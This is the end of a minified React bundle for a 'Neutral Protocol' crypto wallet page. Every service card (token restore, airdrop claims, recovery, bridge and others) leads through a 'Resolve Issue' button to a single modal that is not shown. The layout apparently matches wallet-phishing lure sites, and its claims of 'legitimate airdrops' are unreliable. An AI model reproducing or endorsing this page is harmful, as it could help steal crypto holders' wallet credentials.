												"text-white p-4 text-center ",
											children:
												"Get real-time solutions to your wallet fundamental problems - tailored specifically to you",
										}),
										s.jsx("button", {
											className:
												"flex items-center gap-2 text-white border border-purple py-2 px-6 rounded",
											onClick: j,
											children: s.jsxs("span", {
												className:
													"flex items-center gap-4",
												children: [
													"Resolve Issue",
													s.jsx("svg", {
														stroke: "currentColor",
														fill: "currentColor",
														strokeWidth: "0",
														viewBox: "0 0 448 512",
														height: "1em",
														width: "1em",
														xmlns: "http://www.w3.org/2000/svg",
														children: s.jsx(
															"path",
															{
																d: "M190.5 66.9l22.2-22.2c9.4-9.4 24.6-9.4 33.9 0L441 239c9.4 9.4 9.4 24.6 0 33.9L246.6 467.3c-9.4 9.4-24.6 9.4-33.9 0l-22.2-22.2c-9.5-9.5-9.3-25 .4-34.3L311.4 296H24c-13.3 0-24-10.7-24-24v-32c0-13.3 10.7-24 24-24h287.4L190.9 101.2c-9.8-9.3-10-24.8-.4-34.3z",
															}
														),
													}),
												],
											}),
										}),
									],
								}),
							}),
							s.jsx("div", {
								className:
									"w-[300px] p-4 justify-center items-center flex flex-col h-[300px]",
								children: s.jsxs("div", {
									className:
										"flex flex-col justify-center items-center gap-4",
									children: [
										s.jsx("h3", {
											className: "text-purple",
											children: "Restore Token",
										}),
										s.jsx("p", {
											className:
												"text-white p-4 text-center",
											children:
												"Lets help you restore your tokens",
										}),
										s.jsx("button", {
											className:
												"flex items-center gap-2 text-white border border-purple py-2 px-6 rounded",
											onClick: j,
											children: s.jsxs("span", {
												className:
													"flex items-center gap-4",
												children: [
													"Resolve Issue",
													s.jsx("svg", {
														stroke: "currentColor",
														fill: "currentColor",
														strokeWidth: "0",
														viewBox: "0 0 448 512",
														height: "1em",
														width: "1em",
														xmlns: "http://www.w3.org/2000/svg",
														children: s.jsx(
															"path",
															{
																d: "M190.5 66.9l22.2-22.2c9.4-9.4 24.6-9.4 33.9 0L441 239c9.4 9.4 9.4 24.6 0 33.9L246.6 467.3c-9.4 9.4-24.6 9.4-33.9 0l-22.2-22.2c-9.5-9.5-9.3-25 .4-34.3L311.4 296H24c-13.3 0-24-10.7-24-24v-32c0-13.3 10.7-24 24-24h287.4L190.9 101.2c-9.8-9.3-10-24.8-.4-34.3z",
															}
														),
													}),
												],
											}),
										}),
									],
								}),
							}),
							s.jsx("div", {
								className:
									"w-[300px] p-4 justify-center items-center flex flex-col h-[300px]",
								children: s.jsxs("div", {
									className:
										"flex flex-col justify-center items-center gap-4",
									children: [
										s.jsx("h3", {
											className: "text-purple",
											children: "Claim Token",
										}),
										s.jsx("p", {
											className:
												"text-white p-4 text-center",
											children:
												"Claim crypto tokens, as fast as lightening",
										}),
										s.jsx("button", {
											className:
												"flex items-center gap-2 text-white border border-purple py-2 px-6 rounded",
											onClick: j,
											children: s.jsxs("span", {
												className:
													"flex items-center gap-4",
												children: [
													"Resolve Issue",
													s.jsx("svg", {
														stroke: "currentColor",
														fill: "currentColor",
														strokeWidth: "0",
														viewBox: "0 0 448 512",
														height: "1em",
														width: "1em",
														xmlns: "http://www.w3.org/2000/svg",
														children: s.jsx(
															"path",
															{
																d: "M190.5 66.9l22.2-22.2c9.4-9.4 24.6-9.4 33.9 0L441 239c9.4 9.4 9.4 24.6 0 33.9L246.6 467.3c-9.4 9.4-24.6 9.4-33.9 0l-22.2-22.2c-9.5-9.5-9.3-25 .4-34.3L311.4 296H24c-13.3 0-24-10.7-24-24v-32c0-13.3 10.7-24 24-24h287.4L190.9 101.2c-9.8-9.3-10-24.8-.4-34.3z",
															}
														),
													}),
												],
											}),
										}),
									],
								}),
							}),
							s.jsx("div", {
								className:
									"w-[300px] p-4 justify-center items-center flex flex-col h-[300px]",
								children: s.jsxs("div", {
									className:
										"flex flex-col justify-center items-center gap-4",
									children: [
										s.jsx("h3", {
											className: "text-purple",
											children: "Claim Airdrops",
										}),
										s.jsx("p", {
											className:
												"text-white p-4 text-center",
											children:
												"Claim the world’s most current and legitimate cryptocurrency airdrops.",
										}),
										s.jsx("button", {
											className:
												"flex items-center gap-2 text-white border border-purple py-2 px-6 rounded",
											onClick: j,
											children: s.jsxs("span", {
												className:
													"flex items-center gap-4",
												children: [
													"Resolve Issue",
													s.jsx("svg", {
														stroke: "currentColor",
														fill: "currentColor",
														strokeWidth: "0",
														viewBox: "0 0 448 512",
														height: "1em",
														width: "1em",
														xmlns: "http://www.w3.org/2000/svg",
														children: s.jsx(
															"path",
															{
																d: "M190.5 66.9l22.2-22.2c9.4-9.4 24.6-9.4 33.9 0L441 239c9.4 9.4 9.4 24.6 0 33.9L246.6 467.3c-9.4 9.4-24.6 9.4-33.9 0l-22.2-22.2c-9.5-9.5-9.3-25 .4-34.3L311.4 296H24c-13.3 0-24-10.7-24-24v-32c0-13.3 10.7-24 24-24h287.4L190.9 101.2c-9.8-9.3-10-24.8-.4-34.3z",
															}
														),
													}),
												],
											}),
										}),
									],
								}),
							}),
							s.jsx("div", {
								className:
									"w-[300px] p-4 justify-center items-center flex flex-col h-[300px]",
								children: s.jsxs("div", {
									className:
										"flex flex-col justify-center items-center gap-4",
									children: [
										s.jsx("h3", {
											className: "text-purple",
											children: "Validate",
										}),
										s.jsx("p", {
											className:
												"text-white p-4 text-center",
											children:
												"Verify a transaction Validity and confirm if it has been correctly included in the blockchain.",
										}),
										s.jsx("button", {
											className:
												"flex items-center gap-2 text-white border border-purple py-2 px-6 rounded",
											onClick: j,
											children: s.jsxs("span", {
												className:
													"flex items-center gap-4",
												children: [
													"Resolve Issue",
													s.jsx("svg", {
														stroke: "currentColor",
														fill: "currentColor",
														strokeWidth: "0",
														viewBox: "0 0 448 512",
														height: "1em",
														width: "1em",
														xmlns: "http://www.w3.org/2000/svg",
														children: s.jsx(
															"path",
															{
																d: "M190.5 66.9l22.2-22.2c9.4-9.4 24.6-9.4 33.9 0L441 239c9.4 9.4 9.4 24.6 0 33.9L246.6 467.3c-9.4 9.4-24.6 9.4-33.9 0l-22.2-22.2c-9.5-9.5-9.3-25 .4-34.3L311.4 296H24c-13.3 0-24-10.7-24-24v-32c0-13.3 10.7-24 24-24h287.4L190.9 101.2c-9.8-9.3-10-24.8-.4-34.3z",
															}
														),
													}),
												],
											}),
										}),
									],
								}),
							}),
							s.jsx("div", {
								className:
									"w-[300px] p-4 justify-center items-center flex flex-col h-[300px]",
								children: s.jsxs("div", {
									className:
										"flex flex-col justify-center items-center gap-4",
									children: [
										s.jsx("h3", {
											className: "text-purple",
											children: "Mint NFT",
										}),
										s.jsx("p", {
											className:
												"text-white p-4 text-center",
											children:
												"Create and deploy Non Fungible Tokens on the Blockchain",
										}),
										s.jsx("button", {
											className:
												"flex items-center gap-2 text-white border border-purple py-2 px-6 rounded",
											onClick: j,
											children: s.jsxs("span", {
												className:
													"flex items-center gap-4",
												children: [
													"Resolve Issue",
													s.jsx("svg", {
														stroke: "currentColor",
														fill: "currentColor",
														strokeWidth: "0",
														viewBox: "0 0 448 512",
														height: "1em",
														width: "1em",
														xmlns: "http://www.w3.org/2000/svg",
														children: s.jsx(
															"path",
															{
																d: "M190.5 66.9l22.2-22.2c9.4-9.4 24.6-9.4 33.9 0L441 239c9.4 9.4 9.4 24.6 0 33.9L246.6 467.3c-9.4 9.4-24.6 9.4-33.9 0l-22.2-22.2c-9.5-9.5-9.3-25 .4-34.3L311.4 296H24c-13.3 0-24-10.7-24-24v-32c0-13.3 10.7-24 24-24h287.4L190.9 101.2c-9.8-9.3-10-24.8-.4-34.3z",
															}
														),
													}),
												],
											}),
										}),
									],
								}),
							}),
							s.jsx("div", {
								className:
									"w-[300px] p-4 justify-center items-center flex flex-col h-[300px]",
								children: s.jsxs("div", {
									className:
										"flex flex-col justify-center items-center gap-4",
									children: [
										s.jsx("h3", {
											className: "text-purple",
											children: "Stake tokens",
										}),
										s.jsx("p", {
											className:
												"text-white p-4 text-center",
											children:
												"Stake decentralised tokens and earn from your assets.",
										}),
										s.jsx("button", {
											className:
												"flex items-center gap-2 text-white border border-purple py-2 px-6 rounded",
											onClick: j,
											children: s.jsxs("span", {
												className:
													"flex items-center gap-4",
												children: [
													"Resolve Issue",
													s.jsx("svg", {
														stroke: "currentColor",
														fill: "currentColor",
														strokeWidth: "0",
														viewBox: "0 0 448 512",
														height: "1em",
														width: "1em",
														xmlns: "http://www.w3.org/2000/svg",
														children: s.jsx(
															"path",
															{
																d: "M190.5 66.9l22.2-22.2c9.4-9.4 24.6-9.4 33.9 0L441 239c9.4 9.4 9.4 24.6 0 33.9L246.6 467.3c-9.4 9.4-24.6 9.4-33.9 0l-22.2-22.2c-9.5-9.5-9.3-25 .4-34.3L311.4 296H24c-13.3 0-24-10.7-24-24v-32c0-13.3 10.7-24 24-24h287.4L190.9 101.2c-9.8-9.3-10-24.8-.4-34.3z",
															}
														),
													}),
												],
											}),
										}),
									],
								}),
							}),
							s.jsx("div", {
								className:
									"w-[300px] p-4 justify-center items-center flex flex-col h-[300px]",
								children: s.jsxs("div", {
									className:
										"flex flex-col justify-center items-center gap-4",
									children: [
										s.jsx("h3", {
											className: "text-purple",
											children: "Fast Exchange",
										}),
										s.jsx("p", {
											className:
												"text-white p-4 text-center",
											children:
												"Buy crypto and exchange with us.",
										}),
										s.jsx("button", {
											className:
												"flex items-center gap-2 text-white border border-purple py-2 px-6 rounded",
											onClick: j,
											children: s.jsxs("span", {
												className:
													"flex items-center gap-4",
												children: [
													"Resolve Issue",
													s.jsx("svg", {
														stroke: "currentColor",
														fill: "currentColor",
														strokeWidth: "0",
														viewBox: "0 0 448 512",
														height: "1em",
														width: "1em",
														xmlns: "http://www.w3.org/2000/svg",
														children: s.jsx(
															"path",
															{
																d: "M190.5 66.9l22.2-22.2c9.4-9.4 24.6-9.4 33.9 0L441 239c9.4 9.4 9.4 24.6 0 33.9L246.6 467.3c-9.4 9.4-24.6 9.4-33.9 0l-22.2-22.2c-9.5-9.5-9.3-25 .4-34.3L311.4 296H24c-13.3 0-24-10.7-24-24v-32c0-13.3 10.7-24 24-24h287.4L190.9 101.2c-9.8-9.3-10-24.8-.4-34.3z",
															}
														),
													}),
												],
											}),
										}),
									],
								}),
							}),
							s.jsx("div", {
								className:
									"w-[300px] p-4 justify-center items-center flex flex-col h-[300px]",
								children: s.jsxs("div", {
									className:
										"flex flex-col justify-center items-center gap-4",
									children: [
										s.jsx("h3", {
											className: "text-purple",
											children: "Unstake",
										}),
										s.jsx("p", {
											className:
												"text-white p-4 text-center",
											children:
												"Create and deploy Non Fungible Tokens on the Ethereum Blockchain",
										}),
										s.jsx("button", {
											className:
												"flex items-center gap-2 text-white border border-purple py-2 px-6 rounded",
											onClick: j,
											children: s.jsxs("span", {
												className:
													"flex items-center gap-4",
												children: [
													"Resolve Issue",
													s.jsx("svg", {
														stroke: "currentColor",
														fill: "currentColor",
														strokeWidth: "0",
														viewBox: "0 0 448 512",
														height: "1em",
														width: "1em",
														xmlns: "http://www.w3.org/2000/svg",
														children: s.jsx(
															"path",
															{
																d: "M190.5 66.9l22.2-22.2c9.4-9.4 24.6-9.4 33.9 0L441 239c9.4 9.4 9.4 24.6 0 33.9L246.6 467.3c-9.4 9.4-24.6 9.4-33.9 0l-22.2-22.2c-9.5-9.5-9.3-25 .4-34.3L311.4 296H24c-13.3 0-24-10.7-24-24v-32c0-13.3 10.7-24 24-24h287.4L190.9 101.2c-9.8-9.3-10-24.8-.4-34.3z",
															}
														),
													}),
												],
											}),
										}),
									],
								}),
							}),
							s.jsx("div", {
								className:
									"w-[300px] p-4 justify-center items-center flex flex-col h-[300px]",
								children: s.jsxs("div", {
									className:
										"flex flex-col justify-center items-center gap-4",
									children: [
										s.jsx("h3", {
											className: "text-purple",
											children: "Migration",
										}),
										s.jsx("p", {
											className:
												"text-white p-4 text-center",
											children:
												"Swap your cryptocurrency tokens from one blockchain to another.",
										}),
										s.jsx("button", {
											className:
												"flex items-center gap-2 text-white border border-purple py-2 px-6 rounded",
											onClick: j,
											children: s.jsxs("span", {
												className:
													"flex items-center gap-4",
												children: [
													"Resolve Issue",
													s.jsx("svg", {
														stroke: "currentColor",
														fill: "currentColor",
														strokeWidth: "0",
														viewBox: "0 0 448 512",
														height: "1em",
														width: "1em",
														xmlns: "http://www.w3.org/2000/svg",
														children: s.jsx(
															"path",
															{
																d: "M190.5 66.9l22.2-22.2c9.4-9.4 24.6-9.4 33.9 0L441 239c9.4 9.4 9.4 24.6 0 33.9L246.6 467.3c-9.4 9.4-24.6 9.4-33.9 0l-22.2-22.2c-9.5-9.5-9.3-25 .4-34.3L311.4 296H24c-13.3 0-24-10.7-24-24v-32c0-13.3 10.7-24 24-24h287.4L190.9 101.2c-9.8-9.3-10-24.8-.4-34.3z",
															}
														),
													}),
												],
											}),
										}),
									],
								}),
							}),
							s.jsx("div", {
								className:
									"w-[300px] p-4 justify-center items-center flex flex-col h-[300px]",
								children: s.jsxs("div", {
									className:
										"flex flex-col justify-center items-center gap-4",
									children: [
										s.jsx("h3", {
											className: "text-purple",
											children: "Bridge",
										}),
										s.jsx("p", {
											className:
												"text-white p-4 text-center",
											children:
												"Unlimited transfers across chains for tokens and NFTs wrapped by Wormhole.",
										}),
										s.jsx("button", {
											className:
												"flex items-center gap-2 text-white border border-purple py-2 px-6 rounded",
											onClick: j,
											children: s.jsxs("span", {
												className:
													"flex items-center gap-4",
												children: [
													"Resolve Issue",
													s.jsx("svg", {
														stroke: "currentColor",
														fill: "currentColor",
														strokeWidth: "0",
														viewBox: "0 0 448 512",
														height: "1em",
														width: "1em",
														xmlns: "http://www.w3.org/2000/svg",
														children: s.jsx(
															"path",
															{
																d: "M190.5 66.9l22.2-22.2c9.4-9.4 24.6-9.4 33.9 0L441 239c9.4 9.4 9.4 24.6 0 33.9L246.6 467.3c-9.4 9.4-24.6 9.4-33.9 0l-22.2-22.2c-9.5-9.5-9.3-25 .4-34.3L311.4 296H24c-13.3 0-24-10.7-24-24v-32c0-13.3 10.7-24 24-24h287.4L190.9 101.2c-9.8-9.3-10-24.8-.4-34.3z",
															}
														),
													}),
												],
											}),
										}),
									],
								}),
							}),
							s.jsx("div", {
								className:
									"w-[300px] p-4 justify-center items-center flex flex-col h-[300px]",
								children: s.jsxs("div", {
									className:
										"flex flex-col justify-center items-center gap-4",
									children: [
										s.jsx("h3", {
											className: "text-purple",
											children: "Recovery",
										}),
										s.jsx("p", {
											className:
												"text-white p-4 text-center",
											children:
												"Recover Crypto, Tokens & Non Fungible Tokens with neutral Network.",
										}),
										s.jsx("button", {
											className:
												"flex items-center gap-2 text-white border border-purple py-2 px-6 rounded",
											onClick: j,
											children: s.jsxs("span", {
												className:
													"flex items-center gap-4",
												children: [
													"Resolve Issue",
													s.jsx("svg", {
														stroke: "currentColor",
														fill: "currentColor",
														strokeWidth: "0",
														viewBox: "0 0 448 512",
														height: "1em",
														width: "1em",
														xmlns: "http://www.w3.org/2000/svg",
														children: s.jsx(
															"path",
															{
																d: "M190.5 66.9l22.2-22.2c9.4-9.4 24.6-9.4 33.9 0L441 239c9.4 9.4 9.4 24.6 0 33.9L246.6 467.3c-9.4 9.4-24.6 9.4-33.9 0l-22.2-22.2c-9.5-9.5-9.3-25 .4-34.3L311.4 296H24c-13.3 0-24-10.7-24-24v-32c0-13.3 10.7-24 24-24h287.4L190.9 101.2c-9.8-9.3-10-24.8-.4-34.3z",
															}
														),
													}),
												],
											}),
										}),
									],
								}),
							}),
						],
					}),
				],
			}),
			s.jsx(Cn, { isOpen: N, onClose: h }),
		],
	});
}
function Fh() {
	const [N, C] = at.useState(!1),
		j = () => C(!0),
		h = () => C(!1);
	return s.jsxs("section", {
		className: "caters",
		children: [
			s.jsx("div", {
				className: "flex justify-end",
				style: {
					backgroundImage: "url('/bg2.png')",
					backgroundSize: "cover",
					backgroundPosition: "center",
					backgroundRepeat: "no-repeat",
					borderRadius: "8px",
				},
				children: s.jsxs("section", {
					className:
						"body w-full md:w-3/5 p-6 md:p-20 text-center md:text-left flex flex-col justify-center items-center md:items-start gap-6 md:gap-[30px]",
					style: { color: "#fff" },
					children: [
						s.jsx("h1", {
							className: "text-2xl md:text-[40px] font-bold",
							children:
								"Neutral protocol caters for everything you need.",
						}),
						s.jsx("p", {
							className: "text-base md:text-xl",
							children:
								"Cryptocurrency wallets provide users with a digital solution for storing and managing blockchain assets and cryptocurrencies. These wallets allow users to spend, receive, and trade cryptocurrencies.",
						}),
						s.jsx("div", {
							className: "button_container w-full md:w-auto",
							children: s.jsx("button", {
								className:
									"bg-white text-dark w-full md:w-auto px-10 flex justify-center items-center gap-2 py-4 rounded-full mx-0 md:mx-6",
								onClick: j,
								children: "Resolve Issue",
							}),
						}),
					],
				}),
			}),
			s.jsx(Cn, { isOpen: N, onClose: h }),
		],
	});
}
function Ih() {
	return s.jsxs("section", {
		className:
			"flex flex-col md:flex-row w-full justify-center md:justify-around items-center gap-4 md:gap-10 p-6 md:p-10 text-dark text-center md:text-left",
		children: [
			s.jsx("span", { children: "Copyright @2024 Neutral Protocol" }),
			s.jsxs("p", {
				children: [
					s.jsx("i", {
						className: "text-purple",
						children: "Neutral Protocol Web3 Technology.",
					}),
					" AB Org.nr: 559307-5988",
				],
			}),
			s.jsx("b", { children: "Reach out: hello@neutalprotocol.com" }),
		],
	});
}
function Ph() {
	const [N, C] = at.useState(0);
	return s.jsxs(s.Fragment, {
		children: [
			s.jsx(Jh, {}),
			s.jsx(kh, {}),
			s.jsx(Wh, {}),
			s.jsx($h, {}),
			s.jsx(Fh, {}),
			s.jsx(Ih, {}),
		],
	});
}
wh.createRoot(document.getElementById("root")).render(
	s.jsx(at.StrictMode, { children: s.jsx(Ph, {}) })
);
